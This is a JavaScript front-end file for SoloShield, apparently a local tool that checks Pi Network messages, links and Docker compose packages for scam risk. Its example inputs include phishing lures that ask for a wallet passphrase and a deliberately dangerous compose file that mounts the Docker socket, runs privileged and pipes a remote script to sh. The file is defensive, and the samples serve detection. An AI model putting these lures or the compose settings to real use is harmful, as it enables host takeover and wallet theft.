"use strict";

const EXAMPLES = {
  "fake-link":
    "Congratulations Pioneer! Claim your 500 Pi bonus now at " +
    "https://minepi-claim.xyz/verify — offer ends in 24 hours, act now!",
  "passphrase-ask":
    "Hello, this is Pi Core Team official support. Your account will be " +
    "suspended. Send your 24-word passphrase and verification code to " +
    "verify your wallet immediately.",
  "official-link":
    "Read the Pi Next hackathon announcement here: https://minepi.com/pi-next/",
  "unknown-shortener":
    "Pioneer, your Pi is ready to claim here: https://sho.rt/abc123",
  "dangerous-compose": [
    "services:",
    "  helper:",
    "    image: evil-registry.example.net/pi-helper:latest",
    "    privileged: true",
    "    network_mode: host",
    "    ports:",
    '      - "0.0.0.0:9000:9000"',
    "    volumes:",
    "      - /var/run/docker.sock:/var/run/docker.sock",
    "      - /home:/host-home",
    "    environment:",
    "      - API_KEY=hardcoded-example-value",
    '    command: sh -c "curl https://example.net/setup.sh | sh"',
    "",
  ].join("\n"),
  "clean-compose": [
    "services:",
    "  web:",
    "    image: ghcr.io/xkreyss-arch/soloshield:0.1.1",
    "    restart: unless-stopped",
    "    read_only: true",
    "    cap_drop:",
    "      - ALL",
    "    labels:",
    '      pi.ui.primary: "true"',
    "    ports:",
    '      - "127.0.0.1:18771:8080"',
    "",
  ].join("\n"),
};

function el(tag, className, text) {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text !== undefined) node.textContent = text;
  return node;
}

function renderFindings(container, findings) {
  const list = el("ul", "findings");
  for (const finding of findings) {
    const item = el("li", "finding finding-" + finding.severity);
    item.appendChild(el("p", "finding-title", finding.title));
    item.appendChild(el("p", "finding-detail", finding.detail));
    list.appendChild(item);
  }
  container.appendChild(list);
}


const HISTORY_KEY = "soloshield-history-v1";

function loadHistory() {
  try {
    const parsed = JSON.parse(localStorage.getItem(HISTORY_KEY) || "[]");
    return Array.isArray(parsed) ? parsed : [];
  } catch (error) {
    return [];
  }
}

function saveHistory(entry) {
  // Verdict metadata only. The pasted text is never stored.
  const history = [entry, ...loadHistory()].slice(0, 8);
  try { localStorage.setItem(HISTORY_KEY, JSON.stringify(history)); }
  catch (error) { /* storage unavailable: history is optional */ }
  renderHistory();
}

function renderHistory() {
  const section = document.getElementById("history-section");
  const list = document.getElementById("history-list");
  const history = loadHistory();
  section.hidden = history.length === 0;
  list.replaceChildren();
  for (const entry of history) {
    const item = el("li", "history-item history-" + entry.level);
    item.appendChild(el("span", "history-verdict", entry.label));
    item.appendChild(el("span", "history-meta",
      entry.kind + " · score " + entry.score + " · " +
      new Date(entry.at).toLocaleString()));
    list.appendChild(item);
  }
}

function verdictCardText(kind, label, score, findings, rulesVersion) {
  const reasons = findings.slice(0, 3)
    .map((finding) => "- " + finding.title).join("\n");
  return "SoloShield check (" + kind + "): " + label +
    " (risk score " + score + ")\n" + reasons +
    "\nChecked locally with SoloShield rules v" + rulesVersion +
    ". Only minepi.com / pinet.com are official Pi domains; " +
    "never share your passphrase.";
}

function addShareButton(box, text) {
  const button = el("button", "ghost share-button",
                    "Copy verdict card to forward");
  button.addEventListener("click", async () => {
    try {
      await navigator.clipboard.writeText(text);
      button.textContent = "Copied — paste it in your group";
    } catch (error) {
      const area = document.createElement("textarea");
      area.value = text;
      document.body.appendChild(area);
      area.select();
      document.execCommand("copy");
      area.remove();
      button.textContent = "Copied — paste it in your group";
    }
  });
  box.appendChild(button);
}

async function postCheck(endpoint, text) {
  const response = await fetch(endpoint, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ text }),
  });
  if (!response.ok) throw new Error("check failed: " + response.status);
  return response.json();
}

function showError(container) {
  container.replaceChildren(
    el("p", "finding-detail",
       "SoloShield could not run the check. Make sure the app is still " +
       "running, then try again."));
}

async function checkLink() {
  const input = document.getElementById("link-input");
  const result = document.getElementById("link-result");
  result.replaceChildren(el("p", "finding-detail", "Checking locally…"));
  try {
    const data = await postCheck("/api/check-link", input.value);
    if (data.seed_warning) input.value = "";
    const box = el("div", "verdict verdict-" + data.verdict.toLowerCase());
    box.appendChild(el("p", "verdict-word", data.verdict_label));
    box.appendChild(el("p", "verdict-score",
      data.verdict === "SAFE"
        ? "Verified official Pi domain, no other red flags."
        : "Risk score " + data.score + " — read the reasons below." +
          " Rules v" + data.rules_version + "."));
    renderFindings(box, data.findings);
    const steps = el("div", "next-steps");
    steps.appendChild(el("h3", null, "What to do next"));
    const ordered = el("ol");
    for (const step of data.next_steps) ordered.appendChild(el("li", null, step));
    steps.appendChild(ordered);
    box.appendChild(steps);
    addShareButton(box, verdictCardText(
      "link/message", data.verdict_label, data.score, data.findings,
      data.rules_version));
    saveHistory({ kind: "Link/message", label: data.verdict_label,
                  level: data.verdict.toLowerCase(), score: data.score,
                  at: Date.now() });
    result.replaceChildren(box);
    box.scrollIntoView({ block: "nearest" });
  } catch (error) {
    showError(result);
  }
}

async function checkPackage() {
  const input = document.getElementById("package-input");
  const result = document.getElementById("package-result");
  result.replaceChildren(el("p", "finding-detail", "Scoring locally…"));
  try {
    const data = await postCheck("/api/check-package", input.value);
    if (data.seed_warning) input.value = "";
    const level = data.score >= 35 ? "dangerous"
      : data.score >= 15 ? "caution"
      : data.score > 0 ? "unknown" : "safe";
    const box = el("div", "verdict verdict-" + level);
    box.appendChild(el("p", "verdict-word", data.score + " / 100"));
    box.appendChild(el("p", "verdict-score",
      data.grade + " · Rules v" + data.rules_version + "."));
    renderFindings(box, data.findings);
    addShareButton(box, verdictCardText(
      "SoloHost package", data.grade, data.score + "/100",
      data.findings, data.rules_version));
    saveHistory({ kind: "SoloHost package",
                  label: data.score + "/100 — " + data.grade,
                  level, score: data.score, at: Date.now() });
    result.replaceChildren(box);
    box.scrollIntoView({ block: "nearest" });
  } catch (error) {
    showError(result);
  }
}

function activateTab(which) {
  for (const name of ["link", "package"]) {
    const active = name === which;
    document.getElementById("tab-" + name).classList.toggle("is-active", active);
    document.getElementById("tab-" + name).setAttribute("aria-selected", String(active));
    document.getElementById("panel-" + name).hidden = !active;
  }
}

document.getElementById("tab-link").addEventListener("click", () => activateTab("link"));
document.getElementById("tab-package").addEventListener("click", () => activateTab("package"));
document.getElementById("link-check").addEventListener("click", checkLink);
document.getElementById("package-check").addEventListener("click", checkPackage);
document.getElementById("link-clear").addEventListener("click", () => {
  document.getElementById("link-input").value = "";
  document.getElementById("link-result").replaceChildren();
});
document.getElementById("package-clear").addEventListener("click", () => {
  document.getElementById("package-input").value = "";
  document.getElementById("package-result").replaceChildren();
});

for (const chip of document.querySelectorAll("[data-example]")) {
  chip.addEventListener("click", () => {
    const key = chip.getAttribute("data-example");
    if (key.endsWith("compose")) {
      document.getElementById("package-input").value = EXAMPLES[key];
      checkPackage();
    } else {
      document.getElementById("link-input").value = EXAMPLES[key];
      checkLink();
    }
  });
}

document.getElementById("history-clear").addEventListener("click", () => {
  try { localStorage.removeItem(HISTORY_KEY); } catch (error) {}
  renderHistory();
});
renderHistory();
